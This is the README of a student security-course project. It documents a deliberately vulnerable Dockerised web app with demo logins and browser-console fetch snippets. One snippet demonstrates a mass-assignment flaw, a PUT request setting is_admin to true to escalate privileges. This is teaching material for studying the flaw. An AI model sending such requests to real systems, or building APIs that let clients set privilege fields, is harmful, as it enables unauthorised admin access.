# CS4403FinalProject
- Ryan Nemeti
- Nick Smith
- Dexter Haehnichen

### login info:
admin / admin123
alice / password
bob / password

### terminal commands to run:
docker compose build
docker compose up

### terminal commands to stop:
docker compose down

## Commands to demonstrate vulnerability:

### get profile information:
fetch("/profile/{user}", {
  headers: {
    Authorization: `Bearer ${localStorage.getItem("token")}`
  }
}).then(r => r.json()).then(console.log)

### escalate admin privileges:
fetch("/users/2", {
    method: "PUT",
    headers: {
        "Content-Type": "application/json",
        Authorization: `Bearer ${localStorage.getItem("token")}`
    },
    body: JSON.stringify({
        full_name: "Alice Johnson",
        email: "alice@email.com",
        is_admin: true
    })
})
.then(r => r.json())
.then(console.log);

## Vulnerability notes:

This vulnerability works because the API accepts edits to all three database fields for the user, those being:
- name
- email
- is_admin

Despite the frontend UI not displaying any option to change the is_admin field (for obvious reasons), it was never
actually fixed in the API, allowing it to be changed by the user with a little bit of JS.

Vulnerabilities can be found in schemas.py and main.py.